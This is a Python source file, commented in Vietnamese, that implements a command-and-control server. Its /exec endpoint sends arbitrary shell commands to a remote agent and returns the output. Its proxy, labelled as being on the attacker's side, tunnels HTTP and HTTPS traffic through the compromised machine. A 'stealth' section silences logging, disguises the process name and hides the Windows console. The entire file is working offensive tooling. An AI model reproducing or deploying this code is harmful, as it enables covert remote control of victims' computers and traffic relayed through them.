from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import os
import sys
import ctypes
import builtins
if sys.stdout is None:              # pythonw / không console
    sys.stdout = open(os.devnull, "w")
if sys.stderr is None:
    sys.stderr = open(os.devnull, "w")
try:                                # Windows cmd/pipe hay cp1252/cp1258 -> ép UTF-8, khỏi UnicodeEncodeError
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

# --- stealth: QUIET tắt print; PROC_NAME giả /proc/<pid>/comm trên Linux (15 ký tự) ---
if os.environ.get("QUIET"):
    builtins.print = lambda *a, **k: None
_name = os.environ.get("PROC_NAME")
if _name and sys.platform.startswith("linux"):
    try:
        ctypes.CDLL(None).prctl(15, _name.encode()[:15], 0, 0, 0)   # PR_SET_NAME
    except Exception:
        pass
elif sys.platform == "win32" and os.environ.get("HIDE_CONSOLE"):
    # Windows chỉ giấu cửa sổ console khi đặt HIDE_CONSOLE=1 (đừng giấu khi demo)
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except Exception:
        pass
# --- end ---
from collections import deque
import base64
import json
import socket
import threading
import time

_toks = (os.environ.get("TOKENS") or os.environ.get("TOKEN") or "LAPTOP-TOKEN-999")
VALID_TOKENS = {t.strip() for t in _toks.replace(" ", ",").split(",") if t.strip()}
sessions = {}
sessions_lock = threading.Lock()

PROXY_TOKEN = os.environ.get("PROXY_TOKEN") or sorted(VALID_TOKENS)[0]  # session nhận lệnh từ proxy
PROXY_TIMEOUT = float(os.environ.get("PROXY_TIMEOUT", "15"))            # giây chờ agent trả kết quả GET http://


def get_session(token, sid, client_ip):
    session = sessions.get(token)

    if session is None:
        print(f"[MỚI] Tạo session mới | Token: {token} | IP: {client_ip}")
        sessions[token] = {
            "sid": sid,
            "last_ip": client_ip,
            "buffer": [],
            "task": None,               # task GET http:// server nhờ agent tải
            "result": None,             # kết quả agent gửi về
            "done": threading.Event(),
            "lock": threading.Lock(),
            "tunnels": {},              # cid -> tunnel CONNECT (HTTPS)
            "next_cid": 1,
        }
        return sessions[token]

    if session["sid"] != sid:
        print(f"[KHỞI ĐỘNG LẠI] sid mới ({sid} != {session['sid']}) → Hủy buffer cũ, mở session mới!")
        session["buffer"].clear()
        session["sid"] = sid
        session["task"] = None
        session["result"] = None
        session["done"].set()
        for t in session["tunnels"].values():
            with t["lock"]:
                t["agent_closed"] = True
        session["tunnels"].clear()

    if session["last_ip"] != client_ip:
        print(f"[ĐỔI MẠNG] IP thay đổi: {session['last_ip']} → {client_ip} (Vẫn giữ nguyên session)")
        session["last_ip"] = client_ip

    return session


def take_task(session, sid):
    """Agent gọi để lấy việc GET; chỉ sid đang active mới nhận."""
    if session["sid"] != sid or session["task"] is None:
        return None
    task, session["task"] = session["task"], None
    return task


def collect_frames(session, sid):
    """Gom frame tunnel (open/data/close) cần gửi xuống agent."""
    if session["sid"] != sid:
        return []
    frames = []
    for cid in list(session["tunnels"]):
        t = session["tunnels"].get(cid)
        if t is None:
            continue
        with t["lock"]:
            if t["open_pending"]:
                frames.append({"cid": cid, "op": "open", "host": t["host"], "port": t["port"]})
                t["open_pending"] = False
            while t["up"]:
                data = t["up"].popleft()
                frames.append({"cid": cid, "op": "data", "data": base64.b64encode(data).decode("ascii")})
            if t["client_closed"] and not t["close_sent"]:
                t["close_sent"] = True
                frames.append({"cid": cid, "op": "close"})
        if t["client_closed"] and t["close_sent"]:
            session["tunnels"].pop(cid, None)
    return frames


def apply_frames(session, down):
    """Nhận dữ liệu agent chuyển lên cho tunnel CONNECT."""
    for f in down or []:
        t = session["tunnels"].get(f.get("cid"))
        if t is None:
            continue
        with t["lock"]:
            if f.get("op") == "close":
                t["agent_closed"] = True
            elif f.get("data"):
                t["down"].append(base64.b64decode(f["data"]))


class C2Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        content_length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(content_length)

        try:
            data = json.loads(body.decode("utf-8"))
            token = data.get("token")
            sid = data.get("sid")
            msg = data.get("msg")
        except Exception:
            self.send_response(400)
            self.end_headers()
            return

        if token not in VALID_TOKENS:
            self.send_response(403)
            self.end_headers()
            return

        client_ip = self.client_address[0]
        with sessions_lock:
            session = get_session(token, sid, client_ip)
            session["buffer"].append(msg)
            del session["buffer"][:-200]      # ponytail: giữ 200 msg cuối, khỏi phình RAM
            active_sid = session["sid"]
            buf_size = len(session["buffer"])

            task = take_task(session, sid)
            apply_frames(session, data.get("down"))

            result = data.get("result")
            if result is not None and active_sid == sid:
                session["result"] = result
                session["done"].set()

            frames = collect_frames(session, sid)

        response = json.dumps({
            "status": "ok",
            "active_sid": active_sid,
            "buffer_size": buf_size,
            "task": task,
            "frames": frames,
        }).encode("utf-8")

        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(response)))
        self.end_headers()
        self.wfile.write(response)

    def do_GET(self):
        # Xác minh cho discovery (agent quét TCP) — không đụng session của agent
        from urllib.parse import urlsplit, parse_qs
        u = urlsplit(self.path)
        tok = (parse_qs(u.query).get("token") or [""])[0]
        if u.path == "/discover" and tok in VALID_TOKENS:
            body = json.dumps({
                "service": "c2",
                "c2_port": self.server.server_address[1],
                "proxy_port": getattr(self.server, "proxy_port", 0),
            }).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        elif u.path == "/exec" and tok in VALID_TOKENS and (parse_qs(u.query).get("cmd") or [""])[0]:
            cmd = parse_qs(u.query)["cmd"][0]
            with sessions_lock:
                session = sessions.get(PROXY_TOKEN)
            if session is None:
                self.send_response(503); self.end_headers(); return
            with session["lock"]:
                session["result"] = None
                session["done"].clear()
                with sessions_lock:
                    session["task"] = {"id": int(time.time() * 1000), "cmd": cmd}
                ok = session["done"].wait(PROXY_TIMEOUT)
                result = session["result"]
            if not ok or result is None:
                self.send_response(504); self.end_headers(); return
            body = base64.b64decode(result["body_b64"])
            print(f"[EXEC] {cmd[:80]} -> rc={result['status']} ({len(body)} bytes)", flush=True)
            self.send_response(200, "OK")
            self.send_header("Content-Type", "text/plain; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, format, *args):
        pass


class ProxyHandler(BaseHTTPRequestHandler):
    """Proxy HTTP phía kẻ tấn công: curl -x http://127.0.0.1:1080 ..."""

    def do_GET(self):
        """URL http://... : nhờ agent tải hộ rồi trả nguyên response."""
        url = self.path
        if not url.startswith("http://"):
            self.send_error(400, "Proxy chi nhan URL http://... (https:// thi curl tu gui CONNECT)")
            return

        with sessions_lock:
            session = sessions.get(PROXY_TOKEN)
        if session is None:
            self.send_error(503, "Agent chua ket noi")
            return

        print(f"[PROXY] {self.client_address[0]} GET {url} -> chuyen cho agent...")
        with session["lock"]:
            session["result"] = None
            session["done"].clear()
            task = {"id": int(time.time() * 1000), "url": url}
            with sessions_lock:
                session["task"] = task

            if not session["done"].wait(PROXY_TIMEOUT):
                with sessions_lock:
                    if session["task"] and session["task"]["id"] == task["id"]:
                        session["task"] = None
                self.send_error(504, "Agent khong phan hoi")
                return
            result = session["result"]

        if result is None:
            self.send_error(502, "Agent khoi dong lai giua chung")
            return

        body = base64.b64decode(result["body_b64"])
        self.send_response(result.get("status", 200))
        self.send_header("Content-Type", result.get("content_type", "application/octet-stream"))
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(body)

    def do_CONNECT(self):
        """URL https://... : curl gửi CONNECT host:443, ta chuyển tiếp byte thô qua tunnel.
        TLS vẫn đầu-cuối giữa curl và website đích; agent chỉ làm ống dẫn."""
        host, sep, port_s = self.path.rpartition(":")
        try:
            port = int(port_s)
            assert sep and host
        except (ValueError, AssertionError):
            self.send_error(400, "CONNECT can host:port")
            return

        with sessions_lock:
            session = sessions.get(PROXY_TOKEN)
            if session is None:
                self.send_error(503, "Agent chua ket noi")
                return
            cid = session["next_cid"]
            session["next_cid"] += 1
            t = {
                "host": host,
                "port": port,
                "up": deque(),          # byte curl -> agent
                "down": deque(),        # byte agent -> curl
                "lock": threading.Lock(),
                "open_pending": True,
                "client_closed": False,
                "close_sent": False,
                "agent_closed": False,
            }
            session["tunnels"][cid] = t

        # Trả 200 rồi chuyển sang chế độ byte thô (curl tự bắt tay TLS với đích)
        self.wfile.write(b"HTTP/1.1 200 Connection Established\r\n\r\n")
        self.wfile.flush()
        print(f"[PROXY] {self.client_address[0]} CONNECT {host}:{port} -> tunnel #{cid}")

        self.connection.settimeout(0.05)
        try:
            while True:
                with t["lock"]:
                    chunks = list(t["down"])
                    t["down"].clear()
                    closed = t["agent_closed"]
                for c in chunks:
                    self.connection.sendall(c)
                if closed:
                    break

                try:
                    data = self.connection.recv(16384)
                except socket.timeout:
                    continue
                except OSError:
                    break
                if not data:
                    break
                with t["lock"]:
                    t["up"].append(data)
        finally:
            with t["lock"]:
                t["client_closed"] = True
            self.close_connection = True

    def log_message(self, format, *args):
        pass


if __name__ == "__main__":
    import discover
    HOST = os.environ.get("C2_HOST", "0.0.0.0")
    PORT = int(os.environ.get("C2_PORT", "18443"))
    PROXY_HOST = os.environ.get("PROXY_HOST", "0.0.0.0")
    PROXY_PORT = int(os.environ.get("PROXY_PORT", "18081"))

    # C2 chạy HTTP thường (không cần cert/key)
    server = ThreadingHTTPServer((HOST, PORT), C2Handler)
    server.proxy_port = PROXY_PORT

    proxy = ThreadingHTTPServer((PROXY_HOST, PROXY_PORT), ProxyHandler)
    threading.Thread(target=proxy.serve_forever, daemon=True).start()

    # Beacon UDP để agent/client tự tìm thấy server mà không cần biết IP trước
    discover.announce(VALID_TOKENS, PORT, PROXY_PORT)

    print(f"C2 HTTP đang lắng nghe tại {HOST}:{PORT}...")
    print(f"Proxy HTTP tại http://{PROXY_HOST}:{PROXY_PORT}")
    for ip, _, _ in discover.local_networks():
        if not ip.startswith("127."):
            print(f"  - LAN: C2 http://{ip}:{PORT}/  |  proxy -x http://{ip}:{PROXY_PORT}")
    print(f"  - Discovery UDP {discover.UDP_PORT} (agent: SERVER_URL=auto)")
    print(f"  - http://...  : curl -x http://{PROXY_HOST}:{PROXY_PORT} http://example.com/")
    print(f"  - https://... : curl -x http://{PROXY_HOST}:{PROXY_PORT} https://example.com/  (CONNECT, TLS đầu-cuối)")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nĐang dừng Server...")
        server.server_close()
        proxy.server_close()
